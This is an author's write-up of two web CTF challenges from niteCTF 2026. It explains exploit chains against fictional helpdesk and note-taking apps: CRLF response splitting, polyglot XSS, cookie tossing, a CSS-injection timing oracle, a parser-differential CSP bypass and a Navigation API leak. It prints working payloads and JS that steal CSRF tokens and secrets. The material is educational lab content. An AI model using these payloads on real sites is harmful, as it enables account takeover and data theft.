+++
title = "niteCTF'26: OLT & OMT author writeup"
date = 2026-12-16
draft = false
summary = "Two web challenges I wrote for niteCTF 2026. OLT chains HTTP response splitting, GIF/HTML polyglots, CSS injection, and a connection-pool oracle to steal a CSRF token. OMT layers a parser differential between jsdom and Chrome, a selectedcontent CSP bypass, cookie tossing, a meta refresh bridge, and a Navigation API traversal to leak an hourly shift code."
tags = ["web", "xss", "xs-leaks", "ctf"]
+++

First time writing web challenges. I've authored rev and crypto before, but this was the first time I had to think from the author side on a full client-side chain. Last year I wanted to make a server-side leaks challenge and ran out of time, so this year was something of a revenge arc. I just wanted to present chained challenges where everything builds on what came before.

OLT came out in the first wave at the start of the CTF and ended with 68 solves. OMT I made mid-CTF because I was pissed that OLT got so many solves. It went out in the third wave and ended with 31. There was an unintended solve for OMT by the team that finished first. We'll get to that at the end. Agents go brrrrrrrrrrrrrrrrrrrrr. I thought I had checked for unintended solves but brain fog mid-CTF is real. I couldn't test it properly. That said, I am happy most people who solved it did it the intended way.

---

## OLT

**Category:** web / xs-leaks  
**Flag:** `nite{0n3_l45t_n1t3_w1th_th3_g4ng}`  
**Solves:** 68

> *It's the support team's last night shift, and the break-glass credential is still in the staff vault. You're just a customer... for now.*

Tessera is a helpdesk. Customers open tickets, attach screenshots, and optionally escalate a ticket URL to Trust & Safety, where an admin reviews it.

A good writeup on this one: [gokongggggggg.github.io/Portfolio/writeups/nitectf-olt](https://gokongggggggg.github.io/Portfolio/writeups/nitectf-olt.html). The timing and calibration details there are worth reading alongside this.

### reading the source

The bot logs in as admin, navigates to the escalated URL, and sits there for 75 seconds. It allows popups but closes any new tab after 3 seconds.

```js
const REVIEW_MS = 75_000;
const POPUP_MS  = 3_000;

browser.on('targetcreated', async target => {
  if (target.type() !== 'page') return;
  await sleep(POPUP_MS);
  const p = await target.page().catch(() => null);
  if (p) await p.close().catch(() => {});
});

await page.goto(url, { waitUntil: 'load', timeout: 10_000 }).catch(() => {});
await sleep(REVIEW_MS);
```

The escalation endpoint only accepts links to `helpdesk.tessera.test` or `files.tessera.test`.

The flag lives at `/staff/vault`, readable by agents and above. Agents are created via `/staff/members`, which requires the admin's CSRF token.

```js
app.post('/staff/members', requireRole('admin'), async (req, res) => {
  // promotes username to role (agent or customer)
  await redis.hSet(`user:${target}`, 'role', role);
  res.redirect('/');
});

app.get('/staff/vault', requireRole('admin', 'agent'), (req, res) => {
  res.type('text/plain').send(`Tessera break-glass credential\n\n${FLAG}\n`);
});
```

So the goal is: get the admin's CSRF token, POST to `/staff/members` to promote our account to agent, then GET `/staff/vault`.

The theme API lives on `/api/v1` which uses `cors()` with no restrictions, authenticated by a Bearer API token from the settings page.

```js
const api = express.Router();
api.use(cors());
api.use(async (req, res, next) => {
  const m = /^Bearer (tsk_[a-f0-9]{40})$/.exec(req.get('authorization') || '');
  // ...
});
api.put('/theme', async (req, res) => {
  const theme = cleanTheme(req.body);
  await redis.hSet(`user:${req.apiUser}`, 'theme', JSON.stringify(theme));
  res.json({ ok: true, theme });
});
app.use('/api/v1', api);
```

And the CSRF token is a 32-hex string stored in the session, rendered into every page as `<meta name="csrf-token" content="...">`.

```js
app.get('/api/live/poll', async (req, res) => {
  const timeout = Math.min(Math.max(parseInt(req.query.timeout, 10) || 0, 0), 30000);
  // holds the connection until timeout or an event fires
  const event = await new Promise(resolve => {
    const done = ev => { clearTimeout(timer); live.off(channel, done); resolve(ev); };
    const timer = setTimeout(() => done(null), timeout);
    live.on(channel, done);
    req.on('close', () => done(null));
  });
  res.json({ event });
});
```

That long-poll endpoint is what makes the XS-Leak tick.

---

### script on the attachment host

The attachment upload checks the magic bytes (PNG, JPEG, GIF, WebP) and stores the file under a random 32-hex ID. Files are served by a separate `files.tessera.test` vhost.

```nginx
location ~ "^/(?<fid>[a-f0-9]{32})/(?<fname>[^/]+)$" {
    alias /srv/files/$fid;
    add_header Content-Disposition 'inline; filename="$fname"' always;
    add_header Content-Security-Policy "default-src 'none'; img-src 'self'; style-src 'unsafe-inline'; sandbox" always;
    add_header X-Content-Type-Options nosniff always;
}
```

nginx regex captures hold the **decoded** URI. So `%0d%0a` in the filename becomes a literal CRLF in the header value. Requesting `/<fid>/a%0d%0a%0d%0a.html` splits the response like this:

```
Content-Disposition: inline; filename="a

.html"
Content-Security-Policy: ...    <-- now body text, not a header
X-Content-Type-Options: nosniff <-- also body text
```

The empty line ends the HTTP header block. CSP and `nosniff` fall into the body, and the browser has no policy to enforce. The `.html` extension makes nginx serve it as `text/html`.

The upload check only looks at the first few bytes, so a GIF/HTML polyglot passes: `GIF89a<script>...</script>`. `Content-Length` is still the stored file size, so the headers pushed into the body eat into it. The payload needs trailing padding to avoid truncation.

The escalation feature only accepts links to `helpdesk.tessera.test` or `files.tessera.test`. The split URL is built by hand: `http://files.tessera.test/<fid>/a%0d%0a%0d%0a.html`.

<img src="/assets/media/nitectf26/olt-09-xss-execution.jpg" alt="XSS executing on files.tessera.test with no CSP" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

---

### cookie tossing onto the stylesheet only

`files.tessera.test` and `helpdesk.tessera.test` share the parent domain `tessera.test`, so script on the files host can set a cookie scoped to the whole domain:

```js
document.cookie = `tessera_sid=${OUR_SID}; domain=tessera.test; path=/theme.css`;
```

Browsers send cookies with longer paths first, and express-session takes the first value it sees. For requests to `/theme.css` specifically, the server sees our session and renders our theme. Every other path, including `/desk` and `/api`, still gets the admin cookie. Planting on `/` would make the whole page ours and leave nothing worth stealing — the CSRF token is session-specific so it has to be the admin's session that generates the meta tag we're trying to read.

---

### CSS injection via the theme API

The settings page exposes six color fields. The API (`PUT /api/v1/theme`) is Bearer-authenticated and open to any origin. Values go into `/theme.css` with no escaping beyond blocking `}`, `<`, and `\`:

```css
.topbar { background-color: ${primary} }
.topbar a, .topbar .linkish { color: ${onPrimary} }
.content a, .foot a { color: ${accent} }
.panel { background-color: ${surface} }
.panel, .topbar, .foot { border-color: ${border} }
h1, h2 { color: ${heading} }
```

<img src="/assets/media/nitectf26/olt-10-settings-theme.jpg" alt="Settings page showing six color fields and an API token" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

Without `}` you can't close the current rule. CSS nesting helps: open a nested rule, let the template's own `}` close it.

```
primary = #1f3b57;html:has([content^='ab']) &{background-image:url(/api/live/poll?timeout=700)
```

This becomes:

```css
.topbar { background-color: #1f3b57;html:has([content^='ab']) &{background-image:url(/api/live/poll?timeout=700) }
```

The `}` closes the nested rule, not `.topbar`. Everything after it in the file is now nested inside `.topbar`, which means a second field's `&` refers to `.topbar a, .topbar .linkish` inside `.topbar` and silently matches nothing. That's the trap.

The way out: `X:not(&)` matches every `X` that isn't the parent selector's element. Using a distinct element for each field gives six rules that fire independently:

| field | selector used |
|---|---|
| primary | `&` (`.topbar` itself) |
| onPrimary | `body:not(&)` |
| accent | `.foot:not(&)` |
| surface | `.panel:not(&)` |
| border | `main:not(&)` |
| heading | `h1:not(&)` |

<img src="/assets/media/nitectf26/olt-12b-css-injection-zoom.png" alt="theme.css showing injected CSS oracle rules" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

---

### connection-pool counting oracle

Chrome allows at most 6 connections per pool group. A conditional `url(/api/live/poll?timeout=700)` holds one socket for 700 ms. If N conditions are true, N sockets are taken.

From the XSS page on `files.tessera.test`:

1. PUT the theme with up to six threshold conditions via the API (Bearer auth, CORS allows it).
2. `window.open('http://helpdesk.tessera.test/')`. The popup loads as admin with our CSS applied.
3. After 350 ms, fire six credentialed probes: `fetch('/api/live/poll?timeout=200', {mode:'no-cors', credentials:'include'})`.
4. Count the probes that took over 300 ms. That count equals the number of true conditions.

Before the main loop, calibrate with two anchors: a known-false condition (`content^=" "` can never match a hex string) and a known-true baseline (`meta[name="csrf-token"]` exists on every page). Measure the median response time for each. Set the detection threshold between the two, so network jitter does not flip the result.

The popup is closed by the bot after 3 seconds. One load takes roughly 1 second. The target is the CSRF token in `<meta name="csrf-token" content="<32 hex>">`. Setting six threshold conditions on the next byte gives 7 possible intervals. Three page loads go from 256 to 37 to 6 to 1, so 48 total loads for a full 32-character hex token. The bot has a 75-second window and each load takes roughly 1 second.

One-bit binary search would need 128 loads. That's why the multi-condition-per-load design is in there.

---

### promotion and flag

With the CSRF token leaked:

```js
fetch('http://helpdesk.tessera.test/staff/members', {
  method: 'POST', mode: 'no-cors', credentials: 'include',
  body: new URLSearchParams({ _csrf: token, username: ME, role: 'agent' }),
});
```

The request is same-site, so the admin's `SameSite=Lax` cookie is attached. Our account is promoted. Then:

```
GET /staff/vault

nite{0n3_l45t_n1t3_w1th_th3_g4ng}
```

<img src="/assets/media/nitectf26/olt-flag-vault.jpg" alt="Staff vault showing the OLT flag" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

<div style="aspect-ratio:680/760;max-width:680px;margin:1.5em auto">
<object data="/assets/media/nitectf26/olt-chain.svg" type="image/svg+xml" style="width:100%;height:100%;display:block"></object>
</div>

---

## OMT

**Category:** web / client-side  
**Flag:** `nite{w41t_l3t5_d0_1t_0n3_m0r3_t1m3}`  
**Solves:** 31

> *Added mid-CTF in the third wave, after too many OLT solves. First time I've made a challenge that relies on a customizable-select browser bug I'd read about and thought "someone should build a CTF challenge around that."*

Palimpsest is an archival note-taking app. Notes are written in HTML, validated against an allowlist, and stored exactly as submitted. Finished notes can be sent to an archivist at the archive desk, who reviews them from an isolated `render.palimpsest.test` subdomain.

A good writeup on this one: [k0w4lzk1.vercel.app/blog/nitectf26](https://k0w4lzk1.vercel.app/blog/nitectf26). The approach breakdown there is cleaner than anything I could write from the solver side, so I'll keep this to the author perspective.

### reading the source

The bot pins a specific Chrome for Testing build. When an author does that it is worth paying attention to.

```dockerfile
ARG CHROME_VERSION=160.0.8166.0
```

The bot runs `--js-flags=--jitless,--noexpose_wasm` and `--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE palimpsest.test, EXCLUDE render.palimpsest.test`. No internet — anything we leak has to come back through the app itself. No popups either; popup blocking is left on (unlike OLT where it was disabled). The bot logs in as archivist, visits `GET /desk/<sid>`, and waits 10 seconds.

The app runs on two hostnames from one container:

```yaml
networks:
  default:
    aliases: [palimpsest.test, render.palimpsest.test]
```

That shared container means same-site cookies cross the two origins.

The flag is at `/api/desk/escrow`. To call it you need three things simultaneously:

```js
app.get('/api/desk/escrow', asyncRoute(async (req, res) => {
  if (!req.user || req.user.role !== 'archivist') return res.status(404).json({ error: 'not_found' });
  if (!tokensMatch(req.get('x-csrf-token'), req.session.csrf)) return res.status(403).json({ error: 'invalid_csrf' });
  if (!tokensMatch(req.get('x-desk-shift'), req.session.shift)) return res.status(403).json({ error: 'shift_required' });
  res.json({ key: ESCROW_KEY });
}));
```

The archivist's session cookie (only the bot has it), their CSRF token as a header, and their shift code as a header. Headers mean this can only come from JS running on the same origin as the API — `palimpsest.test`.

The shift code is generated once per hour and given to the archivist at login as a redirect target:

```js
async function currentShift() {
  const fresh = `${crypto.randomBytes(16).toString('hex')}:${Date.now()}`;
  await redis.set('desk:shift', fresh, { NX: true, EX: 3600 });
  const [code] = (await redis.get('desk:shift') || fresh).split(':');
  return { code };
}

// on archivist login:
res.redirect(`/desk?shift=${shift.code}`);
```

It never appears in any page body. That redirect URL is the only place it surfaces — entry 1 in the archivist's tab history.

The comment system is the exfil channel. The archivist can post comments on any submitted note and we can read comments on our own notes via `/api/notes/<id>/comments`.

The note validator (`markup.js`) parses submitted HTML with jsdom, walks the resulting DOM, and rejects any element not on the allowlist. It never rewrites the HTML — it either accepts or rejects, and stores exactly what was submitted.

```js
const ELEMENTS = {
  p: [], br: [], hr: [], span: [], div: [],
  h1: [], h2: [], h3: [], h4: [],
  b: [], i: [], u: [], s: [], em: [], strong: [], small: [], sub: [], sup: [], mark: [], code: [], kbd: [], abbr: [],
  pre: [], blockquote: ['cite'],
  ul: [], ol: ['start', 'reversed'], li: ['value'],
  dl: [], dt: [], dd: [],
  a: ['href'],
  table: [], caption: [], thead: [], tbody: [], tfoot: [], tr: [], td: ['colspan', 'rowspan'], th: ['colspan', 'rowspan', 'scope'],
  details: ['open'], summary: [],
  figure: [], figcaption: [],
  label: [], input: ['type', 'checked', 'disabled'],
  select: ['name', 'disabled', 'multiple'], option: ['value', 'selected', 'disabled', 'label'], optgroup: ['label', 'disabled'],
};
```

`script`, `style`, `meta`, `template`, `button`, `selectedcontent` — all absent. `select`, `option`, `optgroup` — present.

The CSP on every response:

```
script-src 'nonce-RANDOM' 'strict-dynamic'
```

Fresh random nonce per response, plus `strict-dynamic`. No inline scripts, no `unsafe-eval`.

Where note HTML ends up matters:

| path | how the body is rendered |
|---|---|
| `render.palimpsest.test/v/<token>` | written straight into the response (streamed through the HTML parser) |
| `/notes/<id>/print` | written straight into the response |
| `/notes/<id>` (owner view) | `innerHTML = body` via JS |

---

### parser differential

jsdom (parse5) uses the HTML5 "in select" insertion mode and silently drops any start tag that isn't `option`, `optgroup`, `hr`, `select`, `input`, `keygen`, `textarea`, `script`, or `template`. Chrome 135+ keeps those elements because of the customizable select feature and processes them normally.

```
<select><style><option title="</style><script>X</script>">
```

| parser | result |
|---|---|
| parse5 (jsdom) | `select > option[title="</style><script>X</script>"]` (attribute value; no forbidden tags; accepted) |
| Chrome 160.0.8166.0 | `select > style`, then a real `<script>X</script>` |

<div style="aspect-ratio:680/648;max-width:680px;margin:1.5em auto">
<object data="/assets/media/nitectf26/omt-parser-diff.svg" type="image/svg+xml" style="width:100%;height:100%;display:block"></object>
</div>

jsdom sees the script as attribute text and accepts the note. Chrome runs it.

<img src="/assets/media/nitectf26/omt-05-xss-payload-editor.jpg" alt="Note editor showing the XSS payload accepted by the validator" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

---

### getting past the nonce

The helpdesk streams note content through the main document parser on the `/print` and submission-preview paths. Scripts inserted that way are parser-inserted and need a matching nonce.

<img src="/assets/media/nitectf26/omt-07-print-view.jpg" alt="Print view of the note, CSP blocking the injected script" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

The bot runs Chrome for Testing 160.0.8166.0, V8 jitless. Searching the Chromium history from that build forward for `selectedcontent` and CSP turns up [crbug 585891788](https://issues.chromium.org/issues/585891788), fixed in 160.0.8176.0. How it works:

While the parser builds the selected option, the `<selectedcontent>` live update detaches the script it is currently working on. A stray `</b>` runs the adoption agency algorithm, which re-inserts the script without its parser-inserted flag. `'strict-dynamic'` sees an uninserted script and trusts it.

Wrapping the bypass around the parser differential:

```html
<select><button><selectedcontent><b><option selected><div>
<style><option title="</style>
<script>JS</script>
</b></div></option></selectedcontent></button></select>EXTRA">
```

jsdom drops `<button>`, `<selectedcontent>`, `<b>`, `<div>`, and `<style>` inside `<select>`. It sees `<select><option title="...">` with the rest as an attribute value. The sentinel `<hr data-end>` that the validator appends comes through cleanly, so the note is accepted. Chrome builds the full DOM and the bypass fires.

---

### escaping the preview frame

The archivist's desk frames `render.palimpsest.test/v/<token>`, which runs with no session. The app refuses to be framed anywhere else.

The desk listens for messages from the preview frame:

```js
addEventListener('message', e => {
  if (e.origin !== viewer || e.source !== frame.contentWindow) return;
  const msg = e.data || {};
  if (msg.type === 'open' && typeof msg.href === 'string') {
    const url = new URL(msg.href, location.href);
    if (url.origin === location.origin) {
      if (NOTE.test(url.pathname)) location.assign(url.pathname);
    }
  }
});
```

Only paths matching `/notes/<16 hex>` are allowed. That opens the note in the desk window.

`render.palimpsest.test` is same-site with `palimpsest.test`, so a cookie set from the frame with `domain=palimpsest.test` is sent to the app. Setting it on `path=/notes` means it takes priority over the archivist's session on those paths specifically (longer path wins), while `/desk` and `/api` still use the archivist's cookie.

```js
document.cookie = `psid=${ATTACKER_SID}; domain=palimpsest.test; path=/notes`;
parent.postMessage({type: 'open', href: '/notes/<A>'}, '*');
```

The desk opens note A under our session.

---

### navigating without running scripts

Note A's owner view renders the body with `innerHTML`. Scripts never fire that way. But `<meta http-equiv=refresh>` is processed when inserted into the document and CSP has no directive for it.

Hidden inside the same differential wrapper:

```html
...<meta http-equiv=refresh content='0;url=/notes/<B>/print'>">
```

The archivist's window navigates to B's print view, still under the planted cookie. B is streamed through the main parser on the app origin and the bypass fires again.

---

### leaking the shift code via Navigation API

The CSRF token is easy: `/desk` is outside `/notes`, so fetching it returns the archivist's real page with their token in `<meta name="csrf-token">`.

The shift code only appeared in the redirect URL at login — `GET /desk?shift=<code>`. That page is entry 1 in the tab's history.

`navigation.entries()` lists those entries, but `NavigationHistoryEntry.url` is null for any entry whose document had a `no-referrer` referrer policy. The app sends that everywhere.

The URL is still reachable through a traversal:

```js
navigation.addEventListener('navigate', e => {
  if (e.navigationType === 'traverse') {
    const url = e.destination.url; // full URL, not nulled like entries()
    fetch('/api/desk/escrow', {
      headers: {'x-csrf-token': t, 'x-desk-shift': new URL(url).searchParams.get('shift')}
    }).then(r => r.json()).then(j =>
      fetch('/api/notes/<drop>/comments', {
        method: 'POST', keepalive: true,
        headers: {'content-type': 'application/json', 'x-csrf-token': t},
        body: JSON.stringify({text: j.key})
      })
    );
  }
});
navigation.traverseTo(navigation.entries()[1].key);
```

`navigation.traverseTo(key)` fires a `navigate` event before anything unloads, and `destination.url` has the full URL including query string. The traversal is cross-document so `cancelable` is false and the page navigates away anyway. A `fetch` with `keepalive: true` goes out even as the page unloads.

The shift code rotates hourly. A second submission with the code baked into the payload fetches the escrow key and posts it as a comment on a drop note:

```
nite{w41t_l3t5_d0_1t_0n3_m0r3_t1m3}
```

<img src="/assets/media/nitectf26/omt-flag-escrow.jpg" alt="Archive desk escrow key revealing the OMT flag" style="border:1px solid #ccc;max-width:100%;height:auto;display:block;margin:1.5em auto">

<div style="aspect-ratio:680/760;max-width:680px;margin:1.5em auto">
<object data="/assets/media/nitectf26/omt-bot-journey.svg" type="image/svg+xml" style="width:100%;height:100%;display:block"></object>
</div>

---

### Unintended solve

The first team to finish the whole event solved OMT in under two minutes. Agents go brrrrrrrrrrrrrrrrrrrrr.

Looking at the script they left behind, they found two alternative paths to the same primitives.

**`<xmp>` differential.** The intended trigger was `<style>` as a raw-text element inside `<select>`. They used `<xmp>` instead. The structure is:

```html
<select><xmp><span title="</xmp></select>PAYLOAD"></select>
```

jsdom "in select" mode drops both `<xmp>` and `<span>`. Because the span tag is processed as one token (name=span, attribute title=`</xmp></select>PAYLOAD`), the entire gadget payload is absorbed into that attribute value. jsdom never sees it as DOM elements. The validator walks an empty `<select></select>` and passes the note.

Chrome keeps `<xmp>` as a raw-text element. `</xmp>` terminates it. `</select>` ends the select. The parser drops into body context and the payload runs.

**`data:` script src.** Instead of an inline script, the payload uses `<script src='data:text/javascript;base64,...'>`. The selectedcontent CSP bypass fires the same way and `'strict-dynamic'` trusts the re-inserted external script.

Everything else follows the same chain: cookie toss from the render frame, meta refresh bridge through a third note, and the same two-round navigation traversal to leak the shift code and then call escrow.

I thought I had tested for unintended paths but brain fog mid-CTF is real. Most teams who solved it went the intended route, which is what matters. The first team finishing the whole event in under two minutes on a challenge I added mid-CTF was a bit painful to see, but also genuinely impressive.
